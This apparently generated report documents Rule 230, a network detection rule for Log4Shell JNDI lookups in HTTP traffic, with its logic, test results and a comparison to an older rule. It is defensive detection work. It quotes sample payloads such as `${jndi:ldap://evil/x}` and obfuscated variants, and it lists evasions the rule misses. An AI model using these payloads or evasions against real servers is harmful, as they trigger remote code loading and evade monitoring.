PARTIAL — rules/230.log4shell_jndi_http.xml

# Rule 230 — Log4Shell (CVE-2021-44228): PARTIAL

Detects a `${jndi:<scheme>:` lookup (also obfuscated, URL-encoded, or base64 in Authorization: Basic) in any cleartext TCP/HTTP request field; 9/9 crafted attack requests and 7/7 external attack traces alert, 0 alerts on both benign pcaps. Status is PARTIAL because (a) a WORKAROUND (tcp.p_payload scan) replaces a missing rule-usable header attribute and (b) cyberlab was unavailable, so no lab capture exists (crafted + external traces only).

## How the attack works and how the rule detects it
Log4j 2.0-beta9..2.15.0 resolves `${...}` lookups inside logged strings; an attacker puts `${jndi:ldap://evil/x}` in any field the app logs (URI, User-Agent, X-Api-Version, Authorization, body) and the server fetches and runs attacker code. Obfuscations such as `${${::-j}ndi:...}` or `${${lower:j}...}` are resolved by Log4j itself, so a plain string match misses them. Rule 230 is a single-packet THEN rule (delay 0): event 1 calls `em_log4shell_jndi(tcp.p_payload, tcp.payload_len)`, a bounded allocation-free function that URL-decodes + lower-cases, resolves `${lower:x}`, `${upper:x}`, `${name:-x}` innermost-first, then looks for `${jndi:` followed by ldap/ldaps/rmi/dns/iiop/corba/nis/nds/http(s) and ':'; it also decodes the Authorization: Basic value and re-runs the pipeline. Event 2 `(ip.src != ip.dst)` prints the addresses.

## How the attack works and how the rule detects it (added on 2026-11-27, after the run)

_Added for [#62](https://github.com/montimage-projects/security-rule-generator/issues/62), after the run: written from the rule files and this report, with sources limited to those already recorded in the repository. Each rule file gained a matching `Attack:` / `Signal:` / `Sources:` header comment; no rule logic changed._

### Rule 230 — Log4Shell (CVE-2021-44228) JNDI lookup in HTTP

**Attack.** The attacker sends a request in which a field the server logs (URI, User-Agent, X-Api-Version, Referer, Cookie, Authorization or the body) holds a Log4j lookup such as `${jndi:ldap://attacker/x}`. A vulnerable log4j-core (2.0-beta9 to 2.15.0) expands the lookup when it logs the string, connects to the attacker's LDAP or RMI server and loads and runs the class it returns. Attackers hide the word `jndi` with nested lookups that Log4j itself resolves (`${::-j}`, `${lower:J}`, `${env:X:-}`) and with percent-encoding, so a fixed string match misses them.

**Signal.** In the first 4096 bytes of a cleartext TCP segment on any port: `${jndi:` followed by a scheme and `:` (ldap, ldaps, rmi, dns, iiop, corba, nis, nds, http, https), after percent-decoding, lower-casing and resolving the obfuscating lookups; the same test runs on the base64-decoded value of an `Authorization: Basic` header. It is distinctive because ordinary requests carry no JNDI lookup to a remote naming service, while look-alikes such as `${user}`, `${HOME:-/root}`, `${lower:ABC}`, `${java:version}` or the word "jndi" do not resolve to one (crafted benign flows: 0 alerts). The rule does not check direction: the attack travels client to server, but a server response that echoes the lookup would match too.

**Rule logic.** A single-packet ATTACK property, `THEN` with delay 0 s. Event 1 is `#em_log4shell_jndi(tcp.p_payload, tcp.payload_len) == 1`, an allocation-free function on stack buffers: if the segment holds `$` or `%24`, it decodes `%XX` once and lower-cases, resolves `${lower:x}`, `${upper:x}`, `${name:-x}` innermost-first (stack of 64 levels; `${jndi:...}` kept) and searches `${jndi:<scheme>:`. It then looks for `Authorization: Basic ` (any case, one space), base64-decodes the value (standard alphabet, up to 1024 bytes) and runs the same pipeline. Event 2 `(ip.src != ip.dst)` prints the addresses. The rule and the report agree.

**Look-alikes.** Scanning `tcp.p_payload` makes the rule fire on non-HTTP TCP and on any cleartext packet that quotes `${jndi:ldap:`, such as a security blog page (report, not tested). Benign coverage: two benign HTTP pcaps (one crafted) and the 37-pcap check suite, no unexplained alert.

**Evasions.** Missed (report): a payload split across segments or past the first 4096 bytes, TLS, double percent-encoding, and `${base64:..}`, `${date:..}`, `${ctx:..}`, `${sys:..}` obfuscation. Nesting deeper than 64 levels stops the resolution (not tested). Only 10 of the roughly 60 public evasion pcaps were run (all alerted); ldaps captures and most EV variants were not run.

**Sources.**
- Attack: https://logging.apache.org/log4j/2.x/security.html — Apache Log4j security page for CVE-2021-44228 and the fixed versions.
- Attack: https://www.cve.org/CVERecord?id=CVE-2021-44228 — CVE record: attacker-controlled log text makes Log4j load code from LDAP and other JNDI endpoints.
- Attack: https://github.com/nhnghia/log4shell-pcaps — public pcaps of each carrier field and evasion form (EV0–EV8) the attack uses.
- Detection: none found — searched: the run's report and research, landing-page/data/attack-references.json

**References.** Added on 2026-11-27 for #51, after the run: ids taken only from this bundle's files and `landing-page/data/attack-references.json`, without a web search.
- ATT&CK: T1190 https://attack.mitre.org/techniques/T1190/ — Exploit Public-Facing Application
- CVE: CVE-2021-44228 https://nvd.nist.gov/vuln/detail/CVE-2021-44228 — JNDI features of Apache Log4j 2 do not protect against attacker-controlled LDAP and other JNDI endpoints, so an attacker who controls a logged string can run code


## Checks
| Check | Command / evidence | Observed | Status |
|---|---|---|---|
| DPI declared | `dpi_lookup.py check tcp.p_payload tcp.payload_len ip.src ip.dst http.uri http.user_agent http.header` | 7/7 declared | PASS |
| DPI extracted | `probe_attrs.sh <external pcaps> tcp.p_payload http.uri http.user_agent ...` | tcp.p_payload 84 pkts (ldap-http-method-ev0), http.uri/user_agent extracted; `http.header` cannot be used in a rule ("Data type for http.header has not implemented yet") | WORKAROUND |
| Compile (-Werror) + lint | `test_rule.sh --rule rules/230.log4shell_jndi_http.xml --id 230 ...` | 230.so built, no warning | PASS |
| Runtime | same, with `--valgrind` on the final run (`/out/work/main-run.txt`) | exit 0 on every pcap, no valgrind error | PASS |
| Detection | crafted `check/lab/230.log4shell_jndi_http/out/attack.pcap` (A1-A9) | 9 alerts (one per request) | PASS |
| Detection (external) | `compare/new.txt`: 10 external traces + repo pcap | 1 alert each, RESULT PASS | PASS |
| False positives | crafted `out/benign.pcap` (B1-B9 incl. `${user}`, `${HOME:-/root}`, `${lower:ABC}`, `${java:version}`, ordinary Basic auth, "jndi" word) and `check/pcap/http_1flow_p30.pcap` | 0 alerts each | PASS |
| Regression | `regression.sh` vs baseline (36 OK, 0 failing) | rule 230 also fires on `77.log4shel_ldap_uri_params_ev0_1request.pcap` (true detection, registered; 77's own alert unchanged); final 0 failing of 37 | PASS |
| `check/` registration | `add_check.sh` -> `make _check.<name>` | `230.log4shell_jndi_http` (16 alerts) => OK; `77.log4shel_...` (+1 line) => OK. The benign pcap cannot be registered (add_check requires >=1 alert) | PASS |
| Existing-rule search | Step 2 + re-check (`grep -l tcp.p_payload rules/*.xml \| xargs grep -il jndi`) | rule 77 found, compared; re-check found nothing new | — |
| External traces | `compare/new.txt` | 11 traces (10 downloaded + 1 repo), 0 misses, 0 false alerts | NOTE (subset of the repo's ev0..ev8 set) |
| Iterations | Step 6 | 1/5 | — |

## Results per trace
| Trace | Kind | Provenance | Role | Expected | New rule 230 | Existing rule 77 |
|---|---|---|---|---|---|---|
| `check/lab/230.log4shell_jndi_http/out/attack.pcap` | generated | crafted (gen.py), sha256 0e490492641f | attack A1-A9 (plain ldap UA, dns Referer, ldaps Cookie, env-default and lower/upper obfuscation in headers, percent-encoded query, JSON body, base64 Authorization, uppercase) | >=1 | 9 | 0 |
| `.../out/benign.pcap` | generated | crafted, sha256 02661806e446 | benign HTTP (B1-B9) | 0 | 0 | 0 |
| `check/pcap/http_1flow_p30.pcap` | external | repo, sha256 3d4b8ca89a3f | benign HTTP | 0 | 0 | 0 |
| `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` | external | repo, sha256 a8e400806a33 | attack (V3 uri) | >=1 | 1 | 1 |
| ldap-uri-params-ev0.pcap | external | public nhnghia/log4shell-pcaps, sha256 f328c22f25fa | attack (V3 uri, ldap) | >=1 | 1 | 1 |
| ldap-user-agent-ev0.pcap | external | public, sha256 fc7c10462361 | attack (V2, UA) | >=1 | 1 | 1 |
| ldap-user-agent-ev7.pcap | external | public, sha256 10f687b29506 | attack (V2 spaces in name, UA) | >=1 | 1 | 1 |
| ldap-http-method-ev0.pcap | external | public, sha256 655a3e01268b | attack (V6 payload in method position) | >=1 | 1 | 0 |
| ldap-http-method-ev7.pcap | external | public, sha256 6400a67004c6 | attack (V6) | >=1 | 1 | 0 |
| rmi-x-api-version-ev0.pcap | external | public, sha256 9e877e9f6d4e | attack (V4 header) | >=1 | 1 | 0 |
| rmi-x-api-version-ev3.pcap | external | public, sha256 17814d83a345 | attack (V4 header) | >=1 | 1 | 0 |
| ldap-basic-auth-ev7.pcap | external | public, sha256 8eedebe9bc86 | attack (V5 base64) | >=1 | 1 | 0 |
| rmi-basic-auth-ev0.pcap | external | public, sha256 9b7ae46a8247 | attack (V5 base64) | >=1 | 1 | 0 |
| rmi-uri-params-ev8.pcap | external | public, sha256 bca762d016dd | attack (V2+V3, rmi) | >=1 | 1 | 1 |

External pcaps: https://raw.githubusercontent.com/nhnghia/log4shell-pcaps/main/log4shell-{ldap,rmi}-pcaps/<name> (full sha256 in `ext.sha256`). Per-trace counts: `compare/per-trace.txt`.

## Comparison with existing rules
- `rules/77.log4shell_attack.xml` (found in Step 2): checks only `http.uri` and `http.user_agent` (HTTP-classified requests), after URL-decode/lower-case/blank removal, against 16 fixed obfuscated signatures; every signature is an obfuscated form, so a plain `${jndi:ldap://...}` is NOT matched (0 alerts on A1-A9; A1 is the plain form). It alerts on 4 of the 10 downloaded attack traces + the repo pcap (uri/UA variants); misses other headers (X-Api-Version), Authorization base64, body, and requests not classified as HTTP (method position). Rule 230 detects everything 77 detects on these traces plus the other 6 downloaded traces and the crafted variants (A1-A9). Verdict: **new rule adds coverage** (it is a superset on this evidence, so it partly duplicates 77 for URI/User-Agent). Also noted, not touched: 77's description cites CVE-2021-44832 although it implements the Log4Shell (44228) signatures.
- Related, not compared: `34.DoS_UserAgentStr`, `15.nikto` (user-agent lists, different indicator).
- Snort/Suricata/ET Open rules: not searched (none supplied).

## Artifacts
- Rule: `rules/230.log4shell_jndi_http.xml`
- Test: `check/pcap/230.log4shell_jndi_http.pcap` (merge of crafted attack.pcap + 7 external traces, 75 KB), `check/expect/230.log4shell_jndi_http.csv`; `check/expect/77.log4shel_ldap_uri_params_ev0_1request.csv` modified (+1 line, rule 230 true detection)
- Comparison runs: `/out/work/compare/` (`new.txt`, `existing-77.txt`, `per-trace.txt`)
- Lab-dir (crafted generator, not a cyberlab lab): `check/lab/230.log4shell_jndi_http/` (gen.py, PROVENANCE.md, out/attack.pcap, out/benign.pcap)
- DPI request: `docs/dpi-requests/230.log4shell_jndi_http.md`, issue NOT FILED (Issue: no, unattended)
- PR: not opened (PR: no, unattended)

## Sources
- https://www.cve.org/CVERecord?id=CVE-2021-44228 (fetch_intel.py), https://logging.apache.org/log4j/2.x/security.html, https://github.com/nhnghia/log4shell-pcaps
- Pcaps: repo (check/pcap), public (URLs above), crafted (check/lab/230.log4shell_jndi_http/gen.py). No lab capture.

## Limits and assumptions
- cyberlab unavailable: Docker daemon not reachable (`cyberlab doctor`). All generated traffic is crafted (one request per segment); segmented/pipelined requests, TCP reassembly and real server behaviour are UNTESTED. The rule scans per TCP segment: a payload split across segments is missed; only the first 4096 bytes of a segment are scanned.
- WORKAROUND: tcp.p_payload scan instead of a header attribute (cost: per-packet scan guarded by a cheap '$'/'%24'/"authorization: basic" pre-check; also fires on non-HTTP TCP and on TLS-less traffic on any port; it would alert on a legitimate packet that merely discusses ${jndi:ldap:... (e.g. a security blog)).
- Not resolved: ${base64:..}, ${date:..}, ${ctx:..}, ${sys:..} style obfuscation, nesting deeper than 64, double URL-encoding; TLS traffic invisible.
- Only a subset (10 of ~60) of nhnghia/log4shell-pcaps was run (ev0/ev3/ev7/ev8 of several families); ldaps pcapng files and ev1-ev6/ev8 variants not run.
- FP testing: 2 benign HTTP pcaps (one crafted) plus the 37-pcap check suite (no unexplained alert); no large real-world benign corpus.
- ASSUMED (brief): variant scope, ATTACK intent, no thresholds, tcp.p_payload workaround accepted (recommended answers recorded in questions.md; unattended).
- Rule 77's miss on plain `${jndi:ldap://` is an observation from these runs, not changed here.

## Decision
Review and merge rules/230 + docs/dpi-requests/230.log4shell_jndi_http.md (a DPI/engine request, not filed). Rule 230 detects everything rule 77 detects on this evidence and more; the maintainer may prefer to extend or replace rule 77 instead of keeping both (duplicate alerts on URI/User-Agent variants). No PR/issue was created.
